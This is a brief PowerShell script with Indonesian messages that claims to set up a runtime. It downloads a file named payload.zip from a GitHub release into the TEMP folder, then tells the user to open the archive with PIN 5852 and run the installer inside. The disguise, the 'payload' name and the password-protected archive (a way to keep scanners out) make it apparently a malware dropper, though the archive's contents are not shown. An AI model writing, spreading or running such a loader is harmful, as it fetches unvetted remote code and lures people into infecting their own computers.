$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-1x.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/venturolts/peroxy-1x/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
